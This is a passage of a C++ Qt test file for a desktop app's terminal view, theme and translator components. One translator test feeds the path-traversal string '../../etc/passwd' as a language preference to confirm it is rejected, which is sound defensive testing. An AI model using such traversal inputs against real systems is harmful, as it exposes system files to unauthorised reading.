        QVERIFY(view.screenText(3).contains(QString("line %1").arg(rows + 9)));

        // Wide characters take two cells and come back whole.
        view.feed("\x1b[2J\x1b[H日本 ok");
        QCOMPARE(view.lineText(view.scrollbackLines()), QString("日本 ok"));

        // The title comes from OSC 0.
        view.feed("\x1b]0;my title\x07");
        QCOMPARE(view.title(), QString("my title"));
    }

    void terminalRunsAProgramInAPty()
    {
#ifndef Q_OS_WIN
        TerminalView view;
        view.setSize(QSizeF(800, 400));
        QSignalSpy finished(&view, &TerminalView::finished);
        QVERIFY(view.start("/bin/sh", {"-c", "printf 'cols=%s\\n' \"$(tput cols 2>/dev/null || stty size | cut -d' ' -f2)\"; echo \"term=$TERM\"; exit 3"}));
        QVERIFY(finished.wait(5000));
        QCOMPARE(finished.first().first().toInt(), 3);
        const QString text = view.screenText(10);
        QVERIFY2(text.contains(QString("cols=%1").arg(view.columns())), qPrintable(text));
        QVERIFY2(text.contains("term=xterm-256color"), qPrintable(text));
        QVERIFY(!view.running());

        // Typing reaches the program.
        QSignalSpy done(&view, &TerminalView::finished);
        QVERIFY(view.start("/bin/sh", {"-c", "read line; echo \"got:$line\""}));
        view.sendText("abc\r");
        QVERIFY(done.wait(5000));
        QVERIFY2(view.screenText(10).contains("got:abc"), qPrintable(view.screenText(10)));
#endif
    }

    void themeFallsBack()
    {
        QTemporaryDir dir;
        Theme theme(dir.path());
        QCOMPARE(theme.accent(), QString("#FFD60A"));
        QCOMPARE(theme.accentForeground(), QString("black"));
    }

    void themeFollowsHyprlandRounding()
    {
        QTemporaryDir dir;
        const QString response = dir.filePath("response.json"), command = dir.filePath("hyprctl");
        write(command, "#!/bin/sh\ncat '" + response.toUtf8() + "'\n");
        QVERIFY(QFile::setPermissions(command, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner));
        write(response, "{\"int\":0}");

        Theme theme(dir.path(), nullptr, command);
        QCOMPARE(theme.radius(), 0);
        write(response, "{\"int\":6}");
        QTRY_COMPARE(theme.radius(), 6);
    }

    void translatorFallsBackToEnglish()
    {
        QTemporaryDir dir;
        Translator translator(dir.path() + "/language", dir.path());
        QCOMPARE(translator.language(), QString("en"));
        QVERIFY(translator.translate("Main", "Save").isNull());
    }

    void translatorFollowsTheLanguageFile()
    {
        QTemporaryDir dir;
        write(dir.path() + "/language", "pt-BR\n");
        write(dir.path() + "/pt.json", R"({"Save": "Guardar", "Open": "Abrir"})");
        write(dir.path() + "/pt-BR.json", R"({"Save": "Salvar"})");

        Translator translator(dir.path() + "/language", dir.path());
        QCOMPARE(translator.translate("Main", "Save"), QString("Salvar"));
        QCOMPARE(translator.translate("Main", "Open"), QString("Abrir"));
    }

    void translatorPicksPluralForms()
    {
        QTemporaryDir dir;
        write(dir.path() + "/language", "en\n");
        Translator translator(dir.path() + "/language", ":/no-catalogs");
        QCOMPARE(Translator::pluralCategory("en", 1), QString("one"));
        QCOMPARE(Translator::pluralCategory("ru", 22), QString("few"));
        QCOMPARE(Translator::pluralCategory("ar", 11), QString("many"));
    }

    void translatorFollowsThePickInSettings()
    {
        QTemporaryDir dir;
        write(dir.path() + "/language", "pt\n");
        write(dir.path() + "/pt.json", R"({"Save": "Guardar"})");
        write(dir.path() + "/he.json", R"({"Save": "שמירה"})");

        Translator translator(dir.path() + "/language", dir.path());
        QCOMPARE(translator.language(), QString("pt"));
        QSignalSpy changed(&translator, &Translator::changed);

        // A pick wins over the system's language and mirrors the window.
        translator.setPreference("he");
        QCOMPARE(translator.language(), QString("he"));
        QCOMPARE(translator.translate("Main", "Save"), QString("שמירה"));
        QCOMPARE(QGuiApplication::layoutDirection(), Qt::RightToLeft);
        QVERIFY(changed.count() >= 1);

        // Anything that isn't a language code means "follow the system".
        translator.setPreference("../../etc/passwd");
        QCOMPARE(translator.preference(), QString());
        QCOMPARE(translator.language(), QString("pt"));
        QCOMPARE(QGuiApplication::layoutDirection(), Qt::LeftToRight);

        QStringList codes;
        for (const auto &language : translator.languages())
            codes << language.toMap().value("code").toString();
        QCOMPARE(codes, QStringList({"en", "he", "pt"}));
        QCOMPARE(translator.languages().first().toMap().value("name").toString(), QString("English"));
    }

    void translatorFindsTheSystemLanguage()
    {
        const QStringList available{"en", "he", "pt", "pt-BR"};
        QCOMPARE(Translator::systemLanguage({"he-IL", "en-US"}, available), QString("he"));
        QCOMPARE(Translator::systemLanguage({"he_IL"}, available), QString("he"));
        QCOMPARE(Translator::systemLanguage({"pt-BR"}, available), QString("pt-BR"));
        QCOMPARE(Translator::systemLanguage({"pt-PT"}, available), QString("pt"));
        QCOMPARE(Translator::systemLanguage({"zh-Hans-CN", "en-GB"}, available), QString("en"));
        QCOMPARE(Translator::systemLanguage({"C"}, available), QString("en"));
        QCOMPARE(Translator::systemLanguage({}, available), QString("en"));
    }

private:
    static void write(const QString &path, const QByteArray &contents)
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly));
        file.write(contents);
    }
};

QTEST_MAIN(TetherTests)
#include "tether_tests.moc"
